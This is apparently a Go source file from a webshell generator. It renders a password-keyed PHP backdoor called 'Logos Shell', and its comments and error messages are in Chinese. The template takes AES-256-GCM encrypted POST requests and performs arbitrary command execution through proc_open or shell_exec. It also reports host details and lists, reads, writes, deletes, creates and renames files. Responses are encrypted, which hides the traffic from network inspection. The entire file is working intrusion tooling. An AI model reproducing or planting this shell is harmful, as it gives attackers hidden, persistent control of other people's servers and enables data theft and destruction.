package generator

import (
	"fmt"
	"strings"
)

// generateLogos renders the AES-256-GCM Logos shell (PHP 7.3 compatible).
func generateLogos(password string, comments, minify bool) (string, error) {
	header := ""
	if comments {
		hx, err := randomHex(3)
		if err != nil {
			return "", fmt.Errorf("生成随机注释失败: %w", err)
		}
		header = "/* Logos Shell (AES-256-GCM) · " + hx + " */\n"
	}
	code := strings.ReplaceAll(logosTemplate, "__LOGOS_HEADER__\n", header)
	code = strings.ReplaceAll(code, "__LOGOS_PASSWORD__", phpSingleQuote(password))
	if minify {
		code = minifyPHP(code)
	}
	return code, nil
}

// logosTemplate implements the protocol from docs/CONTRACT.md §4.1.
// Wire format: POST raw body = base64(nonce[12] || ciphertext || tag[16]);
// key = SHA256(password + "/logos/v1") raw bytes; plaintext = JSON request.
// Response body = base64(nonce2[12] || ciphertext2 || tag2[16]).
// The template deliberately avoids // comments and heredocs so that minifyPHP
// can safely join lines.
const logosTemplate = `<?php
__LOGOS_HEADER__
header('Content-Type: text/plain; charset=utf-8');
$__logos_key = hash('sha256', '__LOGOS_PASSWORD__' . '/logos/v1', true);
$__logos_in = base64_decode(file_get_contents('php://input'), true);
if ($__logos_in === false || strlen($__logos_in) < 28) {
    http_response_code(400);
    exit;
}
$__logos_iv = substr($__logos_in, 0, 12);
$__logos_tag = substr($__logos_in, -16);
$__logos_ct = substr($__logos_in, 12, strlen($__logos_in) - 28);
$__logos_pt = openssl_decrypt($__logos_ct, 'aes-256-gcm', $__logos_key, OPENSSL_RAW_DATA, $__logos_iv, $__logos_tag);
if ($__logos_pt === false) {
    http_response_code(400);
    exit;
}
$__logos_req = json_decode($__logos_pt, true);
if (!is_array($__logos_req)) {
    http_response_code(400);
    exit;
}
$__logos_op = isset($__logos_req['op']) ? (string)$__logos_req['op'] : '';
$__logos_resp = array('ok' => false, 'error' => '未知操作');
if ($__logos_op === 'ping') {
    $__logos_resp = array(
        'ok' => true,
        'ops' => array('exec', 'list', 'read', 'write', 'delete', 'mkdir', 'rename'),
        'cwd' => getcwd(),
        'uid' => function_exists('posix_geteuid') ? posix_geteuid() : 0,
        'uname' => php_uname('s') . ' ' . php_uname('r'),
        'php' => PHP_VERSION,
    );
} elseif ($__logos_op === 'exec') {
    $__logos_cmd = isset($__logos_req['cmd']) ? (string)$__logos_req['cmd'] : '';
    if ($__logos_cmd === '') {
        $__logos_resp = array('ok' => false, 'error' => '命令为空');
    } else {
        $__logos_out = '';
        $__logos_err = '';
        $__logos_code = -1;
        $__logos_done = false;
        if (function_exists('proc_open')) {
            $__logos_spec = array(0 => array('pipe', 'r'), 1 => array('pipe', 'w'), 2 => array('pipe', 'w'));
            $__logos_proc = @proc_open($__logos_cmd, $__logos_spec, $__logos_pipes);
            if (is_resource($__logos_proc)) {
                if (isset($__logos_pipes[0]) && is_resource($__logos_pipes[0])) {
                    fclose($__logos_pipes[0]);
                }
                $__logos_out = (string)stream_get_contents($__logos_pipes[1]);
                fclose($__logos_pipes[1]);
                $__logos_err = (string)stream_get_contents($__logos_pipes[2]);
                fclose($__logos_pipes[2]);
                $__logos_code = (int)proc_close($__logos_proc);
                $__logos_done = true;
            }
        }
        if (!$__logos_done) {
            $__logos_out = (string)@shell_exec($__logos_cmd . ' 2>&1');
            $__logos_err = '';
            $__logos_code = -1;
        }
        $__logos_resp = array('ok' => true, 'out' => $__logos_out, 'err' => $__logos_err, 'code' => $__logos_code);
    }
} elseif ($__logos_op === 'list') {
    $__logos_p = isset($__logos_req['path']) ? (string)$__logos_req['path'] : '';
    if ($__logos_p === '') {
        $__logos_p = '.';
    }
    $__logos_entries = array();
    if (!is_dir($__logos_p)) {
        $__logos_resp = array('ok' => false, 'error' => '目录不存在: ' . $__logos_p);
    } else {
        $__logos_items = @scandir($__logos_p);
        if ($__logos_items === false) {
            $__logos_resp = array('ok' => false, 'error' => '无法读取目录: ' . $__logos_p);
        } else {
            foreach ($__logos_items as $__logos_name) {
                if ($__logos_name === '.' || $__logos_name === '..') {
                    continue;
                }
                $__logos_full = rtrim($__logos_p, '/\\') . DIRECTORY_SEPARATOR . $__logos_name;
                $__logos_isdir = is_dir($__logos_full);
                $__logos_type = 'file';
                if (is_link($__logos_full)) {
                    $__logos_type = 'link';
                } elseif ($__logos_isdir) {
                    $__logos_type = 'dir';
                }
                $__logos_size = 0;
                if (!$__logos_isdir) {
                    $__logos_sz = @filesize($__logos_full);
                    $__logos_size = $__logos_sz === false ? 0 : (int)$__logos_sz;
                }
                $__logos_pm = @fileperms($__logos_full);
                $__logos_perm = $__logos_pm === false ? '' : substr(sprintf('%o', $__logos_pm), -4);
                $__logos_mt = @filemtime($__logos_full);
                $__logos_mod = $__logos_mt === false ? '' : date('Y-m-d H:i', $__logos_mt);
                $__logos_entries[] = array(
                    'name' => $__logos_name,
                    'path' => $__logos_full,
                    'type' => $__logos_type,
                    'size' => $__logos_size,
                    'perm' => $__logos_perm,
                    'modTime' => $__logos_mod,
                );
            }
            $__logos_resp = array('ok' => true, 'entries' => $__logos_entries);
        }
    }
} elseif ($__logos_op === 'read') {
    $__logos_p = isset($__logos_req['path']) ? (string)$__logos_req['path'] : '';
    if ($__logos_p === '' || (!file_exists($__logos_p) && !is_link($__logos_p))) {
        $__logos_resp = array('ok' => false, 'error' => '文件不存在: ' . $__logos_p);
    } elseif (is_dir($__logos_p)) {
        $__logos_resp = array('ok' => false, 'error' => '目标是目录: ' . $__logos_p);
    } else {
        $__logos_data = @file_get_contents($__logos_p);
        if ($__logos_data === false) {
            $__logos_resp = array('ok' => false, 'error' => '读取失败: ' . $__logos_p);
        } else {
            $__logos_resp = array('ok' => true, 'content' => base64_encode($__logos_data), 'base64' => true, 'size' => strlen($__logos_data));
        }
    }
} elseif ($__logos_op === 'write') {
    $__logos_p = isset($__logos_req['path']) ? (string)$__logos_req['path'] : '';
    $__logos_content = isset($__logos_req['content']) ? (string)$__logos_req['content'] : '';
    $__logos_b64 = isset($__logos_req['base64']) ? (bool)$__logos_req['base64'] : true;
    if ($__logos_p === '') {
        $__logos_resp = array('ok' => false, 'error' => '路径为空');
    } else {
        $__logos_data = $__logos_b64 ? base64_decode($__logos_content, true) : $__logos_content;
        if ($__logos_data === false) {
            $__logos_resp = array('ok' => false, 'error' => '内容 base64 解码失败');
        } else {
            $__logos_dir = dirname($__logos_p);
            if ($__logos_dir !== '' && $__logos_dir !== '.' && !is_dir($__logos_dir)) {
                @mkdir($__logos_dir, 0777, true);
            }
            $__logos_n = @file_put_contents($__logos_p, $__logos_data);
            if ($__logos_n === false) {
                $__logos_resp = array('ok' => false, 'error' => '写入失败: ' . $__logos_p);
            } else {
                $__logos_resp = array('ok' => true, 'written' => $__logos_n);
            }
        }
    }
} elseif ($__logos_op === 'delete') {
    $__logos_p = isset($__logos_req['path']) ? (string)$__logos_req['path'] : '';
    if ($__logos_p === '') {
        $__logos_resp = array('ok' => false, 'error' => '路径为空');
    } elseif (!file_exists($__logos_p) && !is_link($__logos_p)) {
        $__logos_resp = array('ok' => false, 'error' => '路径不存在: ' . $__logos_p);
    } else {
        $__logos_rm = function ($f) use (&$__logos_rm) {
            if (is_link($f) || is_file($f)) {
                return @unlink($f);
            }
            if (is_dir($f)) {
                $items = @scandir($f);
                if ($items !== false) {
                    foreach ($items as $name) {
                        if ($name === '.' || $name === '..') {
                            continue;
                        }
                        if (!$__logos_rm($f . DIRECTORY_SEPARATOR . $name)) {
                            return false;
                        }
                    }
                }
                return @rmdir($f);
            }
            return @unlink($f);
        };
        if ($__logos_rm($__logos_p)) {
            $__logos_resp = array('ok' => true);
        } else {
            $__logos_resp = array('ok' => false, 'error' => '删除失败: ' . $__logos_p);
        }
    }
} elseif ($__logos_op === 'mkdir') {
    $__logos_p = isset($__logos_req['path']) ? (string)$__logos_req['path'] : '';
    if ($__logos_p === '') {
        $__logos_resp = array('ok' => false, 'error' => '目录路径为空');
    } elseif (is_dir($__logos_p)) {
        $__logos_resp = array('ok' => true);
    } elseif (!@mkdir($__logos_p, 0777, true)) {
        $__logos_resp = array('ok' => false, 'error' => '创建目录失败: ' . $__logos_p);
    } else {
        $__logos_resp = array('ok' => true);
    }
} elseif ($__logos_op === 'rename') {
    $__logos_old = isset($__logos_req['old']) ? (string)$__logos_req['old'] : '';
    $__logos_new = isset($__logos_req['new']) ? (string)$__logos_req['new'] : '';
    if ($__logos_old === '' || $__logos_new === '') {
        $__logos_resp = array('ok' => false, 'error' => '路径为空');
    } elseif (!file_exists($__logos_old) && !is_link($__logos_old)) {
        $__logos_resp = array('ok' => false, 'error' => '源路径不存在: ' . $__logos_old);
    } else {
        $__logos_dir = dirname($__logos_new);
        if ($__logos_dir !== '' && $__logos_dir !== '.' && !is_dir($__logos_dir)) {
            @mkdir($__logos_dir, 0777, true);
        }
        if (@rename($__logos_old, $__logos_new)) {
            $__logos_resp = array('ok' => true);
        } else {
            $__logos_resp = array('ok' => false, 'error' => '重命名失败: ' . $__logos_old . ' -> ' . $__logos_new);
        }
    }
}
$__logos_json = json_encode($__logos_resp, JSON_UNESCAPED_UNICODE | JSON_INVALID_UTF8_SUBSTITUTE);
if ($__logos_json === false) {
    $__logos_json = json_encode(array('ok' => false, 'error' => '响应 JSON 编码失败'));
}
$__logos_nonce = random_bytes(12);
$__logos_rtag = '';
$__logos_rct = openssl_encrypt($__logos_json, 'aes-256-gcm', $__logos_key, OPENSSL_RAW_DATA, $__logos_nonce, $__logos_rtag);
if ($__logos_rct === false) {
    http_response_code(500);
    exit;
}
echo base64_encode($__logos_nonce . $__logos_rct . $__logos_rtag);
`
